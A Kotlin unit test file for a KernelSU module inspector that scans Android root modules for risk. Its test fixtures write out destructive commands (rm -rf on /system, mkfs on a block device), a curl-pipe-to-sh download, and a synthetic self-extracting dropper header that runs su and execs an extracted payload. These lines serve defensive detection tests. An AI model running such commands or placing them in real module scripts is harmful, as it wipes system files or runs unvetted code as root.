package me.weishu.kernelsu.pro

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.util.zip.GZIPOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream
import kotlin.random.Random

class ModuleInspectorTest {
    private fun entry(name: String, text: String? = null) =
        ModuleEntryData(name, (text?.length ?: 0).toLong(), text)

    private val prop = entry("module.prop", "id=testmod\nname=测试模块\nversion=v1\nauthor=作者\ndescription=简介\n")

    @Test fun cleanModulePasses() {
        val r = ModuleInspector.inspect(listOf(prop, entry("service.sh", "#!/system/bin/sh\necho hello\n")))
        assertEquals(RiskLevel.PASS, r.level)
        assertEquals("testmod", r.id)
    }

    @Test fun deleteSystemBlocked() {
        val r = ModuleInspector.inspect(listOf(prop, entry("customize.sh", "rm -rf /system/app/Foo\n")))
        assertEquals(RiskLevel.BLOCK, r.level)
    }

    @Test fun formatBlocked() {
        val r = ModuleInspector.inspect(listOf(prop, entry("service.sh", "mkfs.ext4 /dev/block/sda1\n")))
        assertEquals(RiskLevel.BLOCK, r.level)
    }

    @Test fun downloadExecWarns() {
        val r = ModuleInspector.inspect(listOf(prop, entry("service.sh", "curl https://example.com/x.sh | sh\n")))
        assertEquals(RiskLevel.WARN, r.level)
        assertTrue(r.networkHosts.contains("example.com"))
    }

    @Test fun conflictDetection() {
        val a = ModuleInspector.inspect(listOf(
            entry("module.prop", "id=a\nname=A\nversion=1\nmetamodule=1\n"),
            entry("system/app/Foo.apk"), entry("system.prop", "ro.x=1\n"), entry("zygisk/arm64-v8a.so"),
        ))
        val b = ModuleInspector.inspect(listOf(
            entry("module.prop", "id=b\nname=B\nversion=1\nmetamodule=1\n"),
            entry("system/app/Foo.apk"), entry("system.prop", "ro.x=2\n"), entry("zygisk/arm64-v8a.so"),
        ))
        val c = ModuleInspector.conflicts(b, listOf(a))
        assertTrue(c.any { it.level == RiskLevel.BLOCK })
        assertTrue(c.size >= 3)
    }

    @Test fun whitelistTemporaryOnly() {
        val now = 1_000_000L
        val e = WhitelistEntry("mod1", "/system/app", now + 600_000)
        assertTrue(WhitelistLogic.isDeleteAllowed("/system/app/Foo", "mod1", listOf(e), now))
        assertFalse(WhitelistLogic.isDeleteAllowed("/system/app/Foo", "mod1", listOf(e), now + 600_001))
        assertFalse(WhitelistLogic.isDeleteAllowed("/vendor/lib/x", "mod1", listOf(e), now))
        assertTrue(WhitelistLogic.isDeleteAllowed("/data/local/tmp/x", "anyone", emptyList(), now))
        assertEquals(e, WhitelistEntry.parse(e.serialize()))
    }

    @Test fun envCheckEightItems() {
        val items = EnvCheckLogic.evaluate(EnvInput(selinuxEnforcing = false, kernelVersion = "6.1"))
        assertEquals(8, items.size)
        assertEquals(RiskLevel.BLOCK, items[2].level)
    }

    private fun gzip(data: ByteArray): ByteArray {
        val out = ByteArrayOutputStream()
        GZIPOutputStream(out).use { it.write(data) }
        return out.toByteArray()
    }

    private fun zipOf(vararg files: Pair<String, ByteArray>): ByteArray {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zip ->
            for ((name, data) in files) { zip.putNextEntry(ZipEntry(name)); zip.write(data); zip.closeEntry() }
        }
        return out.toByteArray()
    }

    @Test fun rmFrOrderBlocked() {
        val r = ModuleInspector.inspect(listOf(prop, entry("customize.sh", "rm -fr /system/app/Foo\n")))
        assertEquals(RiskLevel.BLOCK, r.level)
    }

    @Test fun standaloneScriptScanned() {
        val bad = ModuleInspector.inspectScript("evil.sh", "#!/bin/sh\nrm -fr /vendor/lib\n".toByteArray())
        assertEquals(RiskLevel.BLOCK, bad.level)
        val ok = ModuleInspector.inspectScript("ok.sh", "#!/bin/sh\necho hi\n".toByteArray())
        assertEquals(RiskLevel.PASS, ok.level)
    }

    @Test fun gzexeAutoSuHighEntropyPayloadBlocked() {
        // 合成夹具：自解压头 + 自动 su + 高熵 ELF 形态载荷（非真实样本）
        val payload = ByteArray(6 * 1024 * 1024)
        Random(42).nextBytes(payload)
        payload[0] = 0x7f; payload[1] = 'E'.code.toByte(); payload[2] = 'L'.code.toByte(); payload[3] = 'F'.code.toByte()
        val header = "#!/bin/sh\nskip=3\nsu -c \"\$0\" \nmkdir -p /tmp/x; tail -n +\$skip \"\$0\" | gzip -d > /tmp/x/p; chmod 700 /tmp/x/p; exec /tmp/x/p\n"
        val script = header.toByteArray() + gzip(payload)
        val r = ModuleInspector.inspectFile("sample.sh", ByteArrayInputStream(script))
        assertEquals(RiskLevel.BLOCK, r.level)
        assertTrue(r.encryptedPayload)
        assertTrue(r.findings.any { it.title.contains("自解压") || it.title.contains("高熵") })
    }

    @Test fun nestedZipAndGzipScanned() {
        val innerScript = "rm -rf /system/framework\n".toByteArray()
        val nested = zipOf("module.prop" to "id=n\nname=N\nversion=1\n".toByteArray(), "inner.zip" to zipOf("service.sh" to innerScript))
        assertEquals(RiskLevel.BLOCK, ModuleInspector.inspectZip(ByteArrayInputStream(nested)).level)
        val gzModule = zipOf("module.prop" to "id=g\nname=G\nversion=1\n".toByteArray(), "payload.gz" to gzip(innerScript))
        assertEquals(RiskLevel.BLOCK, ModuleInspector.inspectZip(ByteArrayInputStream(gzModule)).level)
    }

    @Test fun normalModuleWithSmallBinaryNotBlocked() {
        val smallElf = ByteArray(4096); smallElf[0] = 0x7f; smallElf[1] = 'E'.code.toByte()
        val zip = zipOf(
            "module.prop" to "id=ok\nname=OK\nversion=1\n".toByteArray(),
            "service.sh" to "#!/system/bin/sh\necho hello\n".toByteArray(),
            "bin/helper" to smallElf,
        )
        val r = ModuleInspector.inspectZip(ByteArrayInputStream(zip))
        assertFalse(r.level == RiskLevel.BLOCK)
    }

    @Test fun hashBlacklistMechanism() {
        // 机制验证：哈希计算稳定且黑名单集合可登记（真实样本哈希由发布登记流程写入 knownBadHashes）
        val data = "synthetic".toByteArray()
        assertEquals(ModuleInspector.sha256Hex(data), ModuleInspector.sha256Hex(data.copyOf()))
        assertEquals(64, ModuleInspector.sha256Hex(data).length)
    }
}
